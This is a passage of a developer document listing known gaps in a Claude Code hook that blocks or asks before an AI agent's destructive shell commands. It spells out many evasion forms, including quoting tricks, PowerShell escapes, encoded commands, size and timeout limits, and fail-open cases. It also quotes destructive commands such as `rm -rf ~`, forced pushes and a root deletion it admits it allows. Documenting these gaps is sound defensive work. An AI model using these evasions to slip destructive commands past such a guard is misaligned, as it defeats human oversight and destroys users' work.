# command_guard: known gaps

## What the guard is

**A seatbelt, not a barrier.** `command_guard.py` parses the text of shell commands, so
there will always be forms that escape it. It catches common accidents and obvious hostile
commands. It is **not a sandbox**: a command written to get past it will get past it, and
real isolation needs a real sandbox. This file lists what it is known to miss; the list is
what review has found so far, not a complete one. Being listed here does not mean that a gap
is going to be closed: "Hardening rules" says which ones are.

It is a PreToolUse hook that denies a small set of destructive commands (dropping every
stash, deleting ignored files, force pushes, skipping checks, recursive forced deletion of
the home, a root, the project, `.git`, an outside path or a drive-relative path, downloaded
code piped into an interpreter, reading secret files) and asks the person to confirm the git commands that
discard uncommitted changes, delete untracked files or drop a stash, any command it could
not analyse (rule 8), and merging or approving a pull request or a merge request, or
turning on its auto-merge (rule 9).

Rule 5 **allows** recursive forced deletion under a temp directory: below `/tmp`, below the
folder that `TEMP`, `TMP` or `TMPDIR` names in the guard's environment, and any path that
contains `/AppData/Local/Temp/`. A `TEMP`, `TMP` or `TMPDIR` that names a root, the home,
the project or a directory that holds one of them is ignored: it would make any path there
a temp path. The home, the project, everything in them (`~/*`) and the directories that
hold them are denied before any of this is looked at, under a temp directory too. Rule 5
also allows a relative path inside the project and a target it cannot resolve (see
"Spellings the guard does not catch").

It reads the command as text, with an approximate idea of shell syntax. When it cannot
analyse a command it asks (rule 8, next section). It still fails open in two cases: hook
input that is not what it expects (not JSON, no command in it), and an error of its own
outside the analysis of the command. Both let the call through.

A third case is not the guard's doing, because the guard does not run: `hooks.json`
declares the hook with `"onFailure": "continue"` and a timeout of 10 seconds, so that a
hook that cannot run never stops a session. When the hook cannot be started (no `bash`, or
no Python 3.8 or later on `PATH`: the launcher exits with an error) or does not answer
within its timeout, that setting asks Claude Code to go on with the call, and no rule has
judged it. This is the declared configuration; how Claude Code handles each of those
failures has not been verified by running them. An analysis that takes long is not one of
those failures: 5 seconds after the guard begins, rule 8 answers for it (`ANSWER_BY`, next
section). What can still pass the timeout is what that clock does not see or cannot help:
a machine so busy that the launcher and Python take more than about 4.5 seconds to start
or that gives the process no time at all, a system that refuses the guard a second thread, a disk that does not
answer, and one single operation of Python that takes that long, since no other thread runs
until it ends. Two regular expressions did on 99 000 backslashes in a row (35 seconds, with
no answer within the timeout). They are linear now, and a test applies every expression of
the guard to long runs of some seventy units; that is a search, not a proof that none is left.

How busy that is was measured on one Windows machine, with the hook started as `hooks.json`
does and kept on one logical core together with other processes that never rest. With three
of them the slowest commands were answered 10.2 to 12.0 seconds after the start, with four
12.2 to 13.7 and with eight 15.8 to 18.9: all past the timeout. Most of that is the start:
`git status` took 2.3 to 6.9 seconds with three and 12.6 to 14.0 with eight, so there the
guard is late for every command, whatever its analysis costs. With three on two logical
cores the slowest took 7.4 to 8.2 seconds, and with nothing else on the core under 6.

## Commands the guard does not analyse

- **An analysis that is not over 5 seconds after the guard began** (`ANSWER_BY`, half the
  timeout of the hook). A second thread then answers with rule 8 and ends the process. A
  denial found before that moment wins, and one that only a later reading would have found
  is lost: where somebody is asked, the person gets the question in place of the denial; in
  any other mode the command is still denied, with the reason of rule 8. In the same way, a
  question of rule 2 or 9 becomes the one of rule 8, and a command that a longer analysis
  would have found to be fine is asked. It takes a command built for it: 82 000
  to 97 000 characters of plain words, prose, code or a PowerShell script, quoted or not, took
  0.1 to 0.9 seconds. The slowest ordinary command found, a PowerShell script of 93 000
  characters with typographic quotes handed to `pwsh`, took 1.6 to 3 seconds on a busy
  machine, and was asked already for its length (`MAX_RESPLIT`, below). The same command may be denied on one
  run and asked on another when the denial is found close to the 5 seconds.
- **Longer than 100 000 characters** (`MAX_COMMAND`). Nothing of such a command is analysed:
  the limit keeps the hook fast on hostile input. No rule is applied to it, not even an
  obvious `git push --force` at its start.
- **More than 5 shells inside one another** (`MAX_NESTING`: `bash -c "bash -c ..."`,
  `eval eval ...`). The script of the sixth is not read; the rest of the command is.
- **More readings of wrapper options than the guard follows** (`MAX_REREAD`). An option of
  `sudo`, `xargs` and the like that may take the next word as its value is read both ways
  (see "Programs that run another command" below), and each other reading whose command
  word a rule looks at is read again from that word. Past 20 000 words read again in one
  call the remaining readings are not read; the first reading of every command always is.
  An ordinary command line reads nothing again (in `sudo -u www ls` the other reading
  starts at `www`, which no rule looks at); it takes a command built for it, such as
  `sudo -u git -u git ...` three hundred times. The readings whose command word is `gh` or
  `glab` (rule 9) have a budget of their own, of the same 20 000 words, so that they take
  nothing from the budget of the readings above: with `gh` counted in the same budget,
  `sudo -C git` followed by `-C gh` a hundred and fifty times and `push -f`, denied by
  rule 3 before rule 9, became a question of rule 8. Past their budget the remaining
  readings of `gh` and `glab` are not made, rule 8 asks, and the readings of the other
  commands go on, so a denial they give still wins.
- **More script text than the guard reads in one call** (`MAX_RESPLIT`, three times
  `MAX_COMMAND`: 300 000 characters). Every reading of every script handed to a shell,
  `eval`, `trap`, `cmd` or PowerShell, at any depth, is counted, the first reading of each
  script included. A command line can hand on several scripts (`cmd /r x /c y` reads the
  words after `/r` and, as earlier versions did, those after `/c`; `powershell x -c y`
  reads the implicit command and the words after `-c`; with the PowerShell tool, the line
  is also read without `--%`), and each is read up to three ways (see "Scripts read
  again" below). A script read already in the call, in the same directory and syntax, is
  not read again from as deep or deeper, and a reading that gives the same commands as
  another reading of the same script is not counted. Past 300 000 characters the remaining
  readings are not made, except the one reading of each script that earlier versions of
  the guard made, which is always made (and counted), so that no denial they gave is
  lost. One script of any length the guard analyses, read in its three ways in one
  directory, stays within the limit (judged in four `-WorkingDirectory` values of `pwsh`, a
  long one may not, and rule 8 asks). The readings of a text as its shell reads it (see
  "Text read as its shell reads it") count what they hand on against budgets of their own
  of the same size, and with PowerShell, read as two versions, they spend them sooner. The
  command lines cmd hands to `powershell` and `pwsh`, read after all of them, have one
  budget of their own (`MAX_CMD_HANDED`, below).
  There is no single length from which rule 8 asks: it depends on how the script ends as
  well as on its length, and the answer does not grow with the length. Measured every
  1 000 characters with ``Write-Host "a`nb"; `` repeated as a script that its shell reads
  otherwise than the other readings: handed to `pwsh -c`, it was asked from 80 000
  characters when it ended with the blank after a `;`, never up to 99 000 when it ended
  with the `;`, and, cut inside a statement, only at 88 000 and 95 000; inside `pwsh -c`
  inside `pwsh -c`, from 40 000, never up to 60 000, and only at 50 000, 57 000 and 58 000.
  0.4.0 analysed all of them. A denial the script holds still wins: with
  ``; git push "--for`ce" origin main`` at its end, every length measured from 40 000 to
  99 000 was denied, except where the cut made that text words of `Write-Host`, which
  runs no `git`. Several long scripts in one call may not stay within the limit either, such as `eval` inside `eval` of
  words that are read again, or `pwsh`, `cmd` and `--%` inside one another, each of whose
  levels hands on more than one script. The values of `-WorkingDirectory` given to one
  `powershell` or `pwsh` are bounded as well (see the options of `powershell` and `pwsh`
  under "Scripts read again"): before that bound, `pwsh` with thousands of `-wd` before a
  long script took from 12 to 49 seconds, all of it spent before the limit above was
  reached. With both, and without the deadline above, the slowest commands of 100 000
  characters measured took 6.8 to 8.0 seconds as a hook process, near the 10 seconds
  `hooks.json` gives the guard: with the PowerShell tool, two to four levels of `pwsh -c` around one script in single quotes that
  begins with `` "`a" `` and a word in typographic double quotes (so that every kind of
  reading is made) and goes on with `$(` repeated. A denial found by the last reading came
  after 7.4 seconds in a quiet run and after 11.7, past the timeout, with other work on the
  same machine: such commands are now asked, 5.2 to 5.3 seconds after the hook's Python
  started, when the machine is not short of processors (the first section has the times when
  it is). Without the typographic quotes, four levels around `$(`
  repeated take 2.2 to 2.5 seconds and around `$( ${a} ` repeated 1.7; cmd text that hands
  `pwsh -c` a script of quotes, groups and `$(` units behind five `pwsh ... --% -c` takes
  1.7. Without the two bounds one command took over 30 seconds. Before the analysis was made
  cheaper, measured alongside, the first took 9.7 to 11.0 seconds and the last 2.9; four
  levels around `$(` repeated took up to 5% less than now. The guard keeps what it read of
  each text until the call ends, so long commands take more memory than before: the hook
  process peaked at 234 to 306 MB where it took 106 on the first, at 173 where it took 73 on
  four levels around `$(` repeated, at 82 where it took 44 around `$( ${a} ` repeated, and at
  69 where it took 55 on that cmd text; a short command takes 24, as before. Times are the
  best of three to nine runs on one Windows machine, memory the highest of them. These are
  the worst cases of a sample, not a bound.
- **More PowerShell script text read as its tokenizer bounds it than the guard reads in one
  call** (`MAX_TOKENIZED`, 300 000 characters). A script handed to `powershell`, `pwsh` or
  `Invoke-Expression` that holds a typographic quote or a `${` is read once more, at the
  end of the call (see "PowerShell quotes and braced variables" below); those readings have
  a budget of their own, so that they never take the budget of the readings above. Past
  it they are not made. The command itself is always read so, and not counted.
- **More work on the command lines that cmd hands to `powershell` or `pwsh` than the guard
  does in one call** (`MAX_CMD_HANDED`, 300 000 characters). These command lines are read
  after every other reading of the call (see "The command line cmd hands to `powershell` or
  `pwsh`" below), against one budget for that whole reading: each cmd text and each of its
  variants (without its outer quotes, as Git Bash hands it on, without its redirections) is
  counted before it is scanned, each command line before it is read, and every reading made
  below them (the scripts they hand on, those read again as their tokenizer and their shell
  read them, the tokens read again) in the same count, so that it never takes the budget of
  the readings above. Past it the rest is not read, rule 8 asks, and a denial found before
  still wins. A long command line handed on by cmd spends it soon, since it is scanned once
  for each variant and read several ways, so that rule 8 may ask on a legitimate one (a
  false question): `cmd /c "pwsh -NoProfile -c Write-Output abc; Write-Output abc; ..."` was
  asked from 50 000 characters with either tool, and a script of
  ``Write-Host "Step done: $($x.Name)"; `` repeated, as one word of cmd's script
  (`cmd /c "pwsh -NoProfile -c ..."`), from 9 000 characters with the Bash tool and 15 000
  with the PowerShell tool (at 81 and 85 of the 99 lengths measured), and as separate words
  (`cmd /c pwsh -NoProfile -c '...'`) from 24 000 (at about a third of them); measured every
  1 000 characters, the same before and after the reading of the line a calling program
  builds for cmd was added. A script of
  `Get-ChildItem ... | Where-Object { ... } | ForEach-Object { ... }; ` repeated was not
  asked up to 99 000. Every place the name stands is a reading of its own, up to the end of
  its cmd command, so cmd text that names `pwsh` many times spends it sooner, and a single
  name before a long enough line spends it alone. Cost: the slowest cmd texts of 99 000
  characters measured in the reviews of this reading (`cmd /c "pwsh pwsh pwsh pwsh pwsh -c `
  followed by ``"a" ('b') ‘c’ $(d) `f, `` repeated, with `gh pr merge 1; ` before it, or
  with four `-wd` values, the same units as separate words of cmd's script, which are also
  read as the calling program builds cmd's line, and the same units behind five
  `pwsh ... --% -c` with the PowerShell tool, which took 13 seconds with a budget for each
  kind of reading) took 1.4 to 2.9 seconds as a hook process in quiet runs (the best of
  three), at most 1.09 times what the guard took on them before this reading; in an earlier
  review, up to 7.2 seconds with the process held to a CPU rate about 2.1 to 2.4 times
  slower, at most 1.13 times. Since the analysis was made cheaper, these texts (the units
  alone, with a merge before them, with four `-wd` values and behind five `pwsh ... --% -c`;
  the units as separate words of cmd's script were not measured again) take 0.4 to 1.7
  seconds as a hook process with either tool, the best of three in a quiet run, where they
  took 1.4 to 2.9 before it, measured alongside. On small cmd texts made to spend the whole budget (3 000 to
  12 000 characters of `pwsh` names, `-wd` values or nested `cmd /c` around those units) the
  ratio is larger and the time added small: this reading added 0.34 to 0.44 seconds as a
  hook process, 1.5 to 4.2 times what the guard took before it (0.12 seconds before it, 0.52
  after, for one of 3 000 characters), and 0.6 to 0.9 seconds held to half the CPU (measured
  in the review). Many small cmd texts each with a PowerShell group cost more than their
  characters say, since the budget counts characters and not the texts and lines read: 99 000
  characters of `cmd /c "pwsh pwsh @(N)";` repeated took 1.10 seconds as a hook process with
  the Bash tool, 0.27 before this reading (4.1 times; 2.9 to 4.1 times on similar forms, with
  either tool; measured on a loaded machine in the last review). These are the worst cases of
  a sample, not a bound: a slower or busier machine takes longer.
- **An encoded command handed to PowerShell.** `powershell` or `pwsh` given `-e`, `-ec`,
  `-ea`, an abbreviation of `-EncodedCommand` from `-en` on, or an abbreviation of
  `-EncodedArguments` from `-encodeda` on (written `-x`, `/x` or `--x` alike) runs a script
  the guard cannot read. The rest of the command is analysed.
- **A PowerShell deletion given its parameters by splatting** (`Remove-Item @p`, also `rm`,
  `del` or another remover read in PowerShell syntax): the targets are in a variable the
  guard does not read. The rest of the command is analysed, and a denial found in it still
  wins.
- **PowerShell groups nested more than 32 deep** (`MAX_GROUPS`) in a literal group among the
  words of a command (`git push @(@(@(...'--force'...))) origin main`): the reading that
  gives such a group its values stops at that depth (see "Text read as its shell reads
  it"). The rest of the command is analysed, and a denial found in it still wins.
- **The analysis failed**: any error of the guard while it parsed the command or applied
  the rules.

In the nine cases the guard answers with rule 8 and the same convention as the question of
rule 2 (below): `ask` in the modes `default`, `acceptEdits`, `plan`, `auto` and `dontAsk`,
`deny` in `bypassPermissions`, with a missing mode or with one the guard does not know. A
denial found before the analysis stopped still wins, and the question of rule 8 comes
before the ones of rules 9 and 2. The gaps listed for that question (an allow rule in the settings,
background subagents) apply to this one too.

## Design principle

The shell analysis is approximate, so it may only ever be a reason to **deny** (or to ask).
Never add logic that **allows** something because of what the analysis concluded.

The guard reads the text of the command and nothing else: it starts no program and never
looks into the repository or the folder a command names
(`test_intent_hooks_start_no_process`,
`test_intent_hook_starts_no_process_and_touches_nothing_in_the_named_place`). Never add a
call to git, or to any other program, to make a decision finer: see the next section.

Two attempts at an exception of the form "after a `cd` into a git repository, allow the
deletion" each produced four real deletions under review. The guard cannot know where a
`cd` really lands, so a `cd` out of the session directory never unlocks a deletion
(`test_intent_cd_out_of_session_cwd_never_unlocks_deletion`).

## Commands that discard uncommitted changes are asked, not denied

`git reset --hard`, `git checkout .` and `git restore .` (and the other spellings of
rule 2 that overwrite the whole work tree) lose work only when there are uncommitted
changes. The same holds for the forced change of branch, `git checkout -f` (or `--force`,
with or without a branch) and `git switch -f`, `--force` or `--discard-changes`; for
`git clean -f` without `-x` or `-X` (with them it is denied), which deletes untracked
files; and for `git stash drop`, which deletes one stash (`git stash clear` is denied). All
of them get the question described here, each with its own wording. A dry run
(`git clean -n`) is allowed.

The guard used to find out by running `git status` in the repository the command
named, and denied the command only in a dirty tree. That repository is not trusted, and
git runs what its settings name: a file system monitor (`core.fsmonitor`) in a bare
repository carried inside a clone, a filter driver configured in a submodule, a `.git`
file whose `gitdir:` points at another machine (`//host/share/...`), which makes git open
a connection to it. All of that happened inside the hook, before the person had approved
anything, and each hardening of the call left the next variant. The guard no longer runs
git.

It therefore cannot know whether the tree is dirty, and answers `ask` for every one of
these commands, in any directory, clean or not. Claude Code then shows the person a
confirmation with the reason the guard gives (check `git status`, or keep the changes with
`git stash -u`). The answer depends on the `permission_mode` of the hook input:

- `default`, `acceptEdits`, `plan`, `auto`: `ask` (the documentation says the person is prompted).
- `dontAsk`: `ask` (the documentation says Claude Code denies what would prompt).
- `bypassPermissions`, a missing mode, or any value the guard does not know: `deny`.

The documentation says that `bypassPermissions` "disables permission prompts" and does not
say whether a hook's `ask` survives it, so an `ask` there might run the command with no
confirmation: when the guard cannot rely on someone answering, it denies, and its reason
says that the person can run the command themselves (in Claude Code, a prompt line starting
with `!`). What follows from that:

- **The question is asked in a clean tree too**, and for a folder that is not a
  repository. It cannot be made finer without inspecting the repository.
- **A denial in the same command wins.** `git reset --hard && git push --force` is denied
  by rule 3, not asked.
- **Where nobody can answer, the command is denied.** The Claude Code documentation
  (hooks reference, `permissionDecisionReason`) says: "For `"ask"`, shown to the user in
  the permission prompt. When Claude Code denies the call in a `-p` run where no one can
  answer that prompt, Claude reads the reason in the tool result instead." and, in the
  same reference: "In a `-p` run outside `dontAsk` mode with neither a
  `--permission-prompt-tool` nor a `canUseTool` callback, nobody can answer a prompt. A
  call that would prompt you is denied there unless something approves it, such as a
  PermissionRequest hook." None of the modes has been verified by running it: the table
  above follows the documentation.
- **Known gap, not verified: an allow rule in the settings.** Whether a `permissions.allow`
  rule that matches the command (`Bash(git reset:*)`) pre-empts the prompt of a hook's
  `ask` is not documented. If it does, the command runs with no confirmation.
- **Known gap, not verified: background subagents.** How a subagent that runs in the
  background, with nobody in front of it, handles a hook's `ask` is not documented. The
  guard sees only the `permission_mode` it is given and answers `ask` in the modes above.
- **Another hook can still deny.** The same reference: "When multiple PreToolUse hooks
  return different decisions, precedence is `deny` > `defer` > `ask` > `allow`."

## Merging or approving a pull request is asked, not denied

Rule 9 asks before `gh pr merge` (with any options), `gh pr review` when it approves,
`glab mr merge`, `glab mr accept` and `glab mr approve` (with any options),
`glab mr create --auto-merge`, and `gh api`, `glab api` or a downloader (`curl`, `wget`,
`iwr`, `irm`, `Invoke-WebRequest`, `Invoke-RestMethod`) on an API endpoint that merges or
approves: the REST endpoints of GitHub and GitLab that merge a pull request or a merge
request, approve one, submit a review or merge a branch, whatever the method, the fields
and the event (the guard does not try to prove that a call only reads), and the GraphQL
endpoint when
the command names a mutation that merges, approves or enqueues, or, through `gh api` and
`glab api`, when the guard cannot read the query. Options are read wherever they stand,
before the subcommand too, as `gh` and `glab` read them (`gh -X PUT api ...`,
`gh pr -a=true review 1`); an option written before the subcommand without `=` is read both
as a switch and as one that takes the next word, and an empty word or `-` is passed over
(`gh '' pr merge`). In an endpoint, an expansion of the shell, `cmd` or PowerShell, and
`{branch}` or `:branch`, stand for any text, slashes included, and `{owner}`, `{repo}`,
`:owner` and `:repo` for one segment: the word is asked when some text in their place makes
it the path of an act, and at least one character of a word of that path is written as
text. A `*`, a `?` or a `[...]` is read as a pattern, its own text or any other, inside
quotes and escaped too (asked in vain for a query, below). The GitHub paths are read under
`repos/OWNER/REPO/` and under `repositories/ID/`, the alias GitHub gives a repository by
its number. In a query given with `-F`, every placeholder `gh` fills makes the query
unreadable.
The full list, with what stays allowed,
is in [`docs/COMMAND_GUARD.md`](../../../docs/COMMAND_GUARD.md#pull-requests-merged-or-approved-are-asked).

A merge publishes the work on a shared branch, and an approval stands in for the review
of a person. Whether either is right depends on the pull request, its review, its checks
and the branch it targets, and the guard reads the text of the command and nothing else:
it does not ask the forge, as it does not ask git (see "Design principle"). Merging is
also ordinary work that the person often wants done, so a denial would forbid it where a
question lets the person decide. The question is asked for every such command, whatever
the state of the pull request.

The answer follows the convention of rules 2 and 8 (above): `ask` in the modes
`default`, `acceptEdits`, `plan`, `auto` and `dontAsk`; `deny` in `bypassPermissions`,
with a missing mode or with one the guard does not know, where nobody may be there to
answer. A denial anywhere in the same command wins, the question of rule 8 comes before
it, and it comes before the question of rule 2. The gaps listed for the question of rule 2
(an allow rule in the settings, background subagents) apply to this one too.

What rule 9 asks in vain:

- `gh pr merge --disable-auto`, which only turns auto-merge off: every `gh pr merge` is
  asked.
- A call that only reads one of the REST endpoints of an act, or submits a review that does
  not approve, through `gh api`, `glab api` or a downloader: reading the reviews of a pull
  request (`gh api repos/o/r/pulls/1/reviews`), checking whether it was merged (`gh api
  repos/o/r/pulls/1/merge`, `curl https://api.github.com/repos/o/r/pulls/1/merge`), a review
  that comments (`gh api repos/o/r/pulls/1/reviews -f event=COMMENT -f body=x`). The guard
  does not try to prove that a call only reads: an expansion of the shell, `cmd` or
  PowerShell may give the tool an option, and so a method or an event (`"$(echo -XPUT)"`,
  `%X:~0%`, `!X!`, `?XPUT` with a file named `-XPUT`, `~-`).
- An endpoint whose last part is an expansion or `{branch}`, after text that can begin the
  path of an act (`gh api "repos/$R"`, `gh api "repos/$R/pulls/$N"`, `gh api
  "repos/$R/issues/$N"`, `gh api repos/o/r/pulls/1/$X`, `curl
  "https://api.github.com/repos/$R"`): an expansion may hold any text, slashes included, so
  it may end the path of an act (`$R` may be `o/r/pulls/1/merge`). So is any word of the
  command that ends in a word of such a path after an expansion (`curl -o "$DIR/merge"
  ...`).
- A GraphQL query that only reads, kept in a file or read from the standard input (`gh api
  graphql -F query=@q.graphql`): the guard cannot read it. Also `-f query=@q.graphql`,
  although with `-f` the `@` is literal: any field that begins with `@` is asked.
- A GraphQL query that only reads and holds a `$` escaped with a backtick in PowerShell
  (``query="query(`$n:Int!){viewer{login}}"``): the backtick is read as one the shell may
  still replace.
- A GraphQL query that only reads, given with `-F` and holding `{owner}` or `{repo}` (`gh
  api graphql -F 'query=query { repository(owner: "{owner}", name: "{repo}") { id } }'`): gh
  fills them, so the guard cannot read the query. With `-f` and variables (`-F
  owner='{owner}' -f query='query($owner: String!) ...'`) it is allowed.
- A GraphQL query that only reads, in a call where a word that is not an option or the value
  of one, before any `--`, holds an expansion, a placeholder or a pattern (`gh api graphql
  -f query='{viewer{login}}' "$X"`), or where the command holds a substitution or a
  PowerShell expression (`-H $(cat h)` unquoted, `-H ('x')`): an expansion may give the tool
  an option, a query from a file among them, so the query is not read.
- A word before the subcommand that holds an expansion: it is read both as a switch and as
  an option that takes the next word, so `gh $X pr merge 1` is asked whatever `$X` holds.
- A `?`, a `*` or a `[...]` is read as a pattern, which may stand for any text, inside
  quotes and escaped too, so a query whose path holds an expansion and that ends in an
  expansion is asked: `curl -s "https://api.github.com/repos/$R/commits?sha=$B"`, `gh api
  "repos/$R/issues?labels=$L"`, `gh api
  "repos/$GITHUB_REPOSITORY/pulls?head=$GITHUB_REPOSITORY_OWNER:$BRANCH"`, and with
  PowerShell `irm "https://api.github.com/repos/$repo/issues?labels=$label"`. A query whose
  value ends in a word of an act path is asked too, with no expansion at all: `gh api
  'repos/o/r/commits?path=src/merges'`. A quoted `?` can still reach a shell that globs it: Windows PowerShell 5.1, and `cmd`, drop the inner
  double quotes of a script they hand to bash, so `bash -c 'gh api -X PUT
  "repos/o/r/pulls/1/m?rge"'` with the PowerShell tool runs a merge when a file
  `repos/o/r/pulls/1/merge` exists under the working directory. The same reading asks
  where nothing expands the pattern: one written without quotes with the PowerShell tool
  on Windows, or in the script of `cmd`, which expand none, and a `[...]` inside quotes,
  which only `curl` expands (`gh api -X PUT "repos/o/r/pulls/1/m[e]rge"`).
- `glab mr create --fill -- --auto-merge`, and any `--` right after an option written
  without `=`: the guard does not know which options of `glab mr create` take a value, so
  that `--` may be the value (`-t -- --auto-merge` has the title `--`) and does not end the
  options.
- A GraphQL query that only reads and uses a variable whose name begins with an underscore
  (`query($_n:Int!){...}`): `$_` is read as the special parameter of the shell, or the
  pipeline variable of PowerShell.
- A GraphQL query that only reads and holds `$^` (``gh api graphql -f 'query={viewer{login}}
  # $^'``): `$^` is an automatic variable of PowerShell, so it is read as a part the shell
  may replace, also where the shell is bash, which leaves it as it is.
- A GraphQL call that only reads in a command that names one of the mutations anywhere else
  (`gh pr create --title "Handle mergePullRequest errors" && gh api graphql -f
  query='{viewer{login}}'`): the names are looked for in the whole text of the command.
- A long option of `glab mr create` given `--auto-merge` as its value (`glab mr create
  --title --auto-merge`): the guard looks for `--auto-merge` in every word.
- A subcommand or option written in capitals (`gh PR MERGE 1`, `gh pr review --APPROVE`):
  the guard compares them in lower case.
- A word named like an act after an option written before the subcommand without `=` (`gh pr
  --label merge list`, `gh --help pr merge`): the guard reads the option both as a switch
  and as one that takes the next word, so `merge` is also read as the subcommand.
- The help of an act (`gh pr merge --help`, `gh pr --help merge`): the guard does not read
  `--help` as a request for help.

## Spellings the guard does not catch

How the guard reads a command, for every rule:

- **Commands inside double quotes are not read.** `echo "$(git push --force)"` and
  ``x="`rm -rf ~`"`` run the inner command; the guard takes the whole quoted string as
  text. Only an unquoted `$( ... )` or backticks are analysed. The exception is the script
  handed to a program that runs it: `bash -c "..."`, `sh -c` and the other shells, `eval`
  (also `builtin eval` and `eval --`), `trap` with the Bash tool, `cmd /c`, `/k` or `/r`,
  `powershell` and `pwsh` (see "Scripts read again"), and `Invoke-Expression` (`iex`).
- **PowerShell quotes and braced variables.** PowerShell reads `‘`, `’`, `‚` and `‛` as
  `'`, and `“`, `”` and `„` as `"`, and it reads `${...}` as one variable name up to the
  first `}` a backtick does not escape, whatever quotes it holds, in a double-quoted string
  and in the body of a `@"` here-string too, where it can run past a line that would close
  the here-string; `$$` is a variable of its own, so the `{` after it starts none, and so is
  `@$` at the start of a word, the splatted variable before a script block. The code of a
  `$( )` in a double-quoted string or a `@"` here-string has its own quotes, comments and
  braced variables, which bound nothing outside it; the guard follows them, but not three
  forms that code can hold: a double-quoted string in it whose doubled quote PowerShell
  does not read as an escape (`"$(""")"`), a here-string in it (`"$(@'`, a line, `'@)"`),
  and a `#` after a character a backtick escapes (`` "$(`}##>)" ``), read as a comment
  that PowerShell does not see. With a `${` or a typographic quote in the text, such a
  form can hide a command after the string (`Write-Output ${a'} "$(""")";
  Remove-Item -Recurse -Force C:/; Write-Output "')"` is allowed), as before this
  reading. PowerShell text (the
  command of the PowerShell tool and the script handed to `powershell`, `pwsh` or
  `Invoke-Expression`) that holds one of them is read twice: as earlier versions read it,
  and, after every other reading of the call, as PowerShell's tokenizer bounds it (measured
  with `Parser::ParseInput` on pwsh 7.7.1 and Windows PowerShell 5.1.26100, which agree).
  Text that PowerShell does not parse, such as an unclosed `${`, runs nothing, and is read
  as before. cmd's script is not read so, since cmd reads neither; the `powershell` and
  `pwsh` command lines it hands on are (see "The command line cmd hands to `powershell` or
  `pwsh`"). A quoted string as a
  statement of its own (a line `'@'`), an expression that starts a pipeline (`1 | ...`)
  and the `}` that ends a script block are read as commands named by their text, in both
  readings; no rule looks at such a name.
- **Text read as its shell reads it.** After every other reading of the call, the
  tokenizer reading included, a text is read once more as its shell reads it, and the
  rules are applied to that reading too: it can only add a denial or a question. Bash text
  (the command of the Bash tool and every script handed to a shell or `eval`) is read with
  the escapes bash reads inside double quotes: a backslash before `"`, `\`, `$` or a
  backtick goes and the character stays, and a backslash before a line end goes with it
  (Git Bash 5.2.37 removes a CR LF so too). So `bash -c "git push \"--force\" origin main"`,
  `eval "git reset \"--hard\""` and `bash -c "bash -c \"git push --force\""` are read as
  the commands bash runs. PowerShell text (the command of the PowerShell tool and every
  script handed to `powershell`, `pwsh` or `Invoke-Expression`) is read twice, as pwsh 7.7.1
  and as Windows PowerShell 5.1.26100 read it (measured with a program that prints the
  words it is handed): a backtick, outside quotes and inside double quotes, gives the
  character it escapes (``git push "--for`ce"`` is `--force`), or the control character
  of `` `0 `a `b `f `n `r `t `v ``, `` `e `` in pwsh 7 (5.1 reads `e`) and `` `u{hex} `` in
  pwsh 7 (``"--fo`u{72}ce"``), in the body of a `@"` here-string too; a quote doubled
  inside quotes of its kind is one quote; a NUL ends the word (``"--force`0x"`` is
  `--force`; to a native program both versions cut the whole command line there, and the
  guard keeps the words after it, which can only add a denial); and Windows PowerShell 5.1
  hands a word with a double quote in it to a program so that the program drops the quote
  (`git push origin main '--for"ce'` reaches `git` as `--force`, `env git push origin main
  '--for"ce'` too, and `head '.e"nv'` prints `.env`; `""` inside double quotes too). The
  guard takes for a program every command word that is none of PowerShell's own commands
  (an alias or a function of 5.1 or pwsh 7, a keyword, a Verb-Noun command with one of
  PowerShell's verbs, such as `Get-Content`) nor a script (`.ps1`); a word written with a
  folder is a program. A function of the session or of a module that is no Verb-Noun
  command with one of those verbs is taken for a program too, which can only add a
  denial. A word that begins with a quote ends where that quote closes, as PowerShell ends
  it: `Remove-Item 'C:\'-Recurse -Force` is the path `C:\` and the switch `-Recurse` (a
  quote inside a word does not end it: `build'x'-y` is one word), unless a comma and a word
  follow the quote. A comma list without parentheses is read as each command gets it:
  PowerShell's own commands get an array, whose elements are words of their own, with or
  without blanks around the comma (`Remove-Item -Recurse -Force '.git','x'`, `.git,x` and
  `build ,'C:\'` delete `.git` and `C:\`); a program the guard knows by name (`git`, `gh`,
  `glab`, `cmd`, `pwsh`, `powershell`, the shells, `python`, `node`, `perl`, `ruby`, the
  wrappers that are programs, any `.exe`) gets a list glued to its commas as one word
  (`'--force','x'` is `'--force','x'` in pwsh 7 and `--force,x` in 5.1), and in 5.1 the
  elements apart when a blank touches the comma (`git push origin main ,'--force'` hands
  `git` `--force`); pwsh 7 hands a program the source text of such a list, which the guard
  reads as written. Any other command is read as PowerShell's own commands are, which can
  only add a denial. An assignment whose target is
  words that begin with `$` or `[` (`$x`, `$x, $y`, `[string]$x`, `$a[0]`, `$a[$i + 1]`,
  `$env:X`), with `=`, `+=`, `-=`, `*=`, `/=`, `%=` or `??=`, ends there, and its right side is
  read as a command: `$x = git push -f origin main` is denied (`??=` is read in both
  versions, though 5.1 does not parse it). A target that begins otherwise, such as one with
  an attribute (`[ValidateNotNull()]$x = ...`, read as one word that does not begin so) or
  a target in parentheses or with a group inside its brackets (`$a[ (0) ] = ...`), is not
  recognised, and the right side is read as before. cmd's script is never read so; the
  `powershell` and `pwsh` command lines it hands on are, after it (see the next item). A
  literal group among the words of a command, in `( )`, `@( )` or `$( )`, gives the command
  its values, each a word of its own: strings (a double-quoted one without `$`) and literal
  groups, each maybe behind a cast (`[string]` joins an array with spaces) or a unary comma,
  joined by commas (an array) and by `+` (a string, or an array when the first value is
  one; a comma binds tighter than `+`), with comments, line continuations (a backtick
  before a line end) and line ends where PowerShell takes them (after the opening, after an
  operator, before the closing), and, in `@( )` and `$( )`, statements ended by `;` or a
  line end. A here-string inside a group is a string (a `@"` one with its escapes read,
  and none that holds a `$`), and the line ends of a here-string may be CR LF. `git push @('--force') origin main`,
  `git reset ('--ha'+'rd')`, `git push @(\n'--force'\n) origin main`,
  `git push ([string]'--force') origin main` and `Remove-Item -Recurse -Force @('build','.git')`
  are read as the commands PowerShell runs. Glued after a word and a `$`, its value is part
  of the word (`x$('--force')` is the one word `x--force`); named by `&` or `.`, with
  blanks, comments or line continuations between them, it is the command
  (`& ('git') push -f origin main`, ``& <#c#> `<LF>('git') push -f origin main``). Groups nested more than 32 deep
  (`MAX_GROUPS`) are not read, and rule 8 asks. The scripts read so (not the
  command itself) are counted against a budget of their own of 300 000 characters, and the
  scripts those readings hand on against budgets of their own of the same size; past them
  rule 8 asks.
- **The command line cmd hands to `powershell` or `pwsh`.** cmd has no groups and no
  single quotes: it hands `powershell` and `pwsh` a group as written, and they read it as a
